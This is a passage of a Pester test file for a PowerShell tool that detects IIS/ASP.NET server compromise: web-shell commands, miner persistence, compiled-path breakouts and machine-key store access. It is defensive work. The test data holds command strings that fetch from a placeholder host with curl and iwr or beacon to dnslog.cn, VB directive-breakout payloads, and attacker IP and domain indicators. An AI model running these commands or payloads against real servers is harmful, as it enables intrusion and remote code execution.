            @{ Text = 'cmd /c nslookup a1b2.dnslog.cn'; Ind = 'dnslog.cn' }
            @{ Text = 'cmd /c echo HELLO_PS && curl http://198.51.100.7/x'; Ind = 'hello_' }
            @{ Text = 'cmd /c echo MARKER_7 & powershell iwr https://198.51.100.7/a'; Ind = 'marker_' }
            @{ Text = 'cmd /c echo "===A===" & curl http://198.51.100.7/b'; Ind = 'echo "===' }
        ) {
            $r = Get-CommandRuleMatch $Text $true
            $r.RuleId | Should -Be 'NEM-CMD-002'
            $r.Severity | Should -Be 'Medium'
            $r.Confidence | Should -Be 'Moderate'
            $r.MatchedIndicators | Should -Contain $Ind
        }
        It 'needs the web server process and, for the recon words, a URL: <Text> (web <Web>)' -ForEach @(
            @{ Text = 'cmd /c echo WRITE_OK'; Web = $false }
            @{ Text = 'cmd /c echo HELLO_WORLD'; Web = $true }
            @{ Text = 'cmd /c echo MARKER_1 > x.txt'; Web = $true }
            @{ Text = 'echo WRITE_OKAY'; Web = $true }
        ) {
            Get-CommandRuleMatch $Text $Web | Should -BeNullOrEmpty
        }
        It 'keeps these words out of the High list' {
            Test-CmdIoc 'cmd /c echo WRITE_OK ZCANARY HELLO_ http://x' | Should -BeFalse
        }
        It 'rates <Text> as a one-vendor step (NEM-CMD-001, web <Web>)' -ForEach @(
            @{ Text = 'reg query HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0'; Web = $true; Conf = 'Moderate' }
            @{ Text = 'reg.exe query "HKU\S-1-5-82-1\Software\Microsoft\ASP.NET"'; Web = $false; Conf = 'Low' }
            @{ Text = 'cmd /c .\daemon.exe --config config.json >> daemon.log'; Web = $false; Conf = 'Low' }
        ) {
            $r = Get-CommandRuleMatch $Text $Web
            $r.RuleId | Should -Be 'NEM-CMD-001'
            $r.Confidence | Should -Be $Conf
        }
        It 'does not take <Text> for that step' -ForEach @(
            @{ Text = 'reg add HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0 /v x' }
            @{ Text = 'reg query HKLM\SOFTWARE\Microsoft\ASP.NET.Core' }
            @{ Text = 'daemon.exe --config other.json' }
        ) {
            Get-CommandRuleMatch $Text $true | Should -BeNullOrEmpty
        }
    }

    Context 'MyDaemon miner persistence (ThreatLocker, OffSec)' {
        It 'knows the task by its description and action: <Desc> / <Action> is <Hit>' -ForEach @(
            @{ Desc = 'Background agent.'; Action = 'C:\ProgramData\MyDaemon\watchdog.cmd'; Hit = $true }
            @{ Desc = 'Background agent.'; Action = 'cmd.exe /c "C:\Users\a\AppData\Local\x\watchdog.cmd"'; Hit = $true }
            @{ Desc = 'Background agent.'; Action = 'C:\Tools\agent.exe'; Hit = $false }
            @{ Desc = 'Keeps the service up.'; Action = 'C:\ProgramData\x\watchdog.cmd'; Hit = $false }
            @{ Desc = ''; Action = ''; Hit = $false }
        ) {
            Test-MyDaemonTask $Desc $Action | Should -Be $Hit
        }
        It 'knows a start value that runs watchdog.cmd: <Value> is <Hit>' -ForEach @(
            @{ Value = 'C:\Users\a\AppData\Local\MyDaemon\watchdog.cmd'; Hit = $true }
            @{ Value = '"C:\ProgramData\x\watchdog.cmd"'; Hit = $true }
            @{ Value = 'watchdog.cmd'; Hit = $true }
            @{ Value = 'C:\x\mywatchdog.cmd'; Hit = $false }
            @{ Value = 'C:\x\watchdog.cmd.bak'; Hit = $false }
        ) {
            $Value -match $MyDaemonStartRx | Should -Be $Hit
        }
        It 'checks the Startup shortcut, the task, the service and the Run value' {
            $Source | Should -Match "-eq 'MyDaemon-Agent\.lnk'"
            $Source | Should -Match 'Test-MyDaemonTask \$t\.Description \$acts'
            $Source | Should -Match "\`$s\.Name -eq 'MyDaemon'"
            $Source | Should -Match '\$v -match \$MyDaemonStartRx'
            ([regex]::Matches($Source, "-RuleId 'NEM-PERSIST-002'")).Count | Should -Be 4
        }
    }

    Context 'spellings that slipped past the patterns (Dalili, Patzke, SigmaHQ)' {
        It 'finds the breakout with a VB hex number in a .compiled record: <Vp>' -ForEach @(
            @{ Vp = '/x/:&quot;,&amp;HF)&#xA;#If P=0' }
            @{ Vp = '/x/:&quot;,&HF)&#xA;#If P=0' }
            @{ Vp = '/x/:&quot;,&amp;O17)&#xA;#If P=0' }
        ) {
            @(Get-CompiledBreakout "<preserve resultType=`"3`" virtualPath=`"$Vp`" hash=`"1`" />")[0] | Should -Be 'VB directive closure and line break in virtualPath'
        }
        It 'finds the hex number in a stored page path' {
            ('"/~/:",&HF)' + [char]0x2028 + '#If P=0') -match $StoredPathBreakRx | Should -BeTrue
        }
        It 'finds the hex number in the logged path: <Line>' -ForEach @(
            @{ Line = '2026-12-20 10:00:00 10.0.0.5 GET /:%22,%26HF)%23If - 80' }
            @{ Line = '2026-12-20 10:00:00 10.0.0.5 GET /:",&O17) - 80' }
        ) {
            $Line | Should -Match $QuoteRx
        }
        It 'reads a plus as the space IIS logs for it' {
            (Get-UrlFeatures '/a/..+/v.aspx' '').HasTraversal | Should -BeTrue
            (Get-UrlFeatures '/a/..+/b/..+/v.aspx' '').HasRepeatedTraversal | Should -BeTrue
            $m = @(Invoke-NemRules ([pscustomobject]@{ UriStem = '/WinSxS/x/default.aspx'; UriQuery = 'Shared+Sub+New' }) | Where-Object RuleId -eq 'NEM-HTTP-001')
            $m.Count | Should -Be 1
            $m[0].MatchedIndicators | Should -Contain 'shared-sub-new'
        }
        It 'takes popout.aspx as a compile target (HoneyLabs)' {
            $m = @(Invoke-NemRules ([pscustomobject]@{ UriStem = '/owa/PushNotifications/popout.aspx'; UriQuery = '%23Const%20P=1' }) | Where-Object RuleId -eq 'NEM-HTTP-001')
            $m.Count | Should -Be 1
            $m[0].MatchedIndicators | Should -Contain 'aspnet-compile-path'
        }
        It 'takes an encoded tilde as a short-name probe: <Stem> is <Role>' -ForEach @(
            @{ Stem = '/web%7E1.con'; Role = 'Stage' }
            @{ Stem = '/web%7e1.con'; Role = 'Stage' }
            @{ Stem = '/web%u007e1.con'; Role = 'Stage' }
            @{ Stem = '/a%7Ex.htm'; Role = $null }
        ) {
            Get-Iis2BleedRole ([pscustomobject]@{ HttpStatus = '404'; Win32Status = '0'; UriStem = $Stem; HttpMethod = 'GET' }) | Should -Be $Role
        }
    }

    Context 'machine keys kept per identity (Dalili, Hayabusa)' {
        It 'lists every store of auto-generated keys without reading a key' -Skip:($env:OS -ne 'Windows_NT') {
            New-Item -Path 'TestRegistry:\M\4.0.30319.0\AutoGenKeys\S-1-5-82-1' -Force | Out-Null
            New-Item -Path 'TestRegistry:\M\2.0.50727.0\AutoGenKeys\S-1-5-82-2' -Force | Out-Null
            New-Item -Path 'TestRegistry:\U\Software\Microsoft\ASP.NET\4.0.30319.0' -Force | Out-Null
            New-ItemProperty -Path 'TestRegistry:\U\Software\Microsoft\ASP.NET\4.0.30319.0' -Name 'AutoGenKeyV4' -Value ([byte[]](1, 2)) -PropertyType Binary | Out-Null
            New-Item -Path 'TestRegistry:\E\Software\Microsoft\ASP.NET\4.0.30319.0' -Force | Out-Null
            $r = @(Get-AutoGenKeyStores @('TestRegistry:\M', 'TestRegistry:\Missing') @('TestRegistry:\U', 'TestRegistry:\E'))
            $r.Count | Should -Be 3
            ($r | Where-Object Path -like '*4.0.30319.0\AutoGenKeys').Ids | Should -Be 'S-1-5-82-1'
            ($r | Where-Object Path -like '*2.0.50727.0\AutoGenKeys').Ids | Should -Be 'S-1-5-82-2'
            ($r | Where-Object Path -like 'TestRegistry:\U*').Ids | Should -Be 'AutoGenKeyV4'
        }
        It 'looks in both .NET versions, the 32-bit view and the loaded user hives, and says so in the rotation advice' {
            $Source | Should -Match "Get-AutoGenKeyStores @\('HKLM:\\SOFTWARE\\Microsoft\\ASP\.NET', 'HKLM:\\SOFTWARE\\WOW6432Node\\Microsoft\\ASP\.NET'\) \`$aspHives"
            $Source | Should -Match 'Keys/exfil note.*2\.0\.50727\.0.*WOW6432Node.*same SID'
        }
    }

    Context 'WScript.Shell loaded by the web server (Sysmon 7; ThreatLocker, Patzke)' {
        It 'reads only the wshom.ocx loads from the Sysmon log' {
            $Source | Should -Match "Get-Evt -LogName 'Microsoft-Windows-Sysmon/Operational' -Id 7 -Data @\{ ImageLoaded ="
            $Source | Should -Match "-RuleId 'NEM-LOAD-001'"
        }
        It 'rates a load by w3wp.exe: <Image>, classic ASP <Asp>' -ForEach @(
            @{ Image = 'C:\Windows\System32\inetsrv\w3wp.exe'; Asp = $false; Conf = 'Moderate' }
            @{ Image = 'C:\Windows\SysWOW64\inetsrv\w3wp.exe'; Asp = $true; Conf = 'Low' }
            @{ Image = 'C:\Windows\System32\cscript.exe'; Asp = $false; Conf = $null }
        ) {
            $r = Get-WshomLoadRating $Image $Asp
            if ($Conf) { $r.Severity | Should -Be 'Medium'; $r.Confidence | Should -Be $Conf } else { $r | Should -BeNullOrEmpty }
        }
    }

    Context 'catalogue' {
        It 'lists the first-hand indicators of the eighteenth pass' {
            foreach ($ip in '160.119.71.127', '91.92.47.16', '209.222.98.192', '93.152.221.84', '154.217.234.2', '111.77.228.4', '5.180.31.24', '85.11.167.176') { $IocIPs | Should -Contain $ip; $SharedInfraIPs | Should -Not -Contain $ip }
            foreach ($ip in '103.47.145.180', '141.98.11.215', '51.158.203.95', '165.227.148.134') { $IocIPs | Should -Contain $ip; $SharedInfraIPs | Should -Contain $ip }
            foreach ($d in '179-43-183-154.sslip.io', '179.43.183.154.nip.io', 'ftp2.zhzy999.net', 'd.zhzy999.net') { $IocDomains | Should -Contain $d }
            foreach ($h in '33e2972836180534766168e6971e8ac2ec098b849bba6fa6de45499e6d86bad0', '6256c955f4f406ec5bdecdcb5f64c10bbb05981e23f58f3956760d8ca3b92938') { $IocHashes.ContainsKey($h) | Should -BeTrue -Because $h }
        }
        It 'leaves out the public XMRig build, per-run files and the services attackers abuse' {
            $IocHashes.ContainsKey('b4cb89df0aaa03aea57a4d91359c6a2ce6034b9ecc0c8d36f381e79d9b2b435c') | Should -BeFalse
            foreach ($d in 'sslip.io', 'nip.io', 'dnslog.cn') { $IocDomains | Should -Not -Contain $d }
        }
    }
}
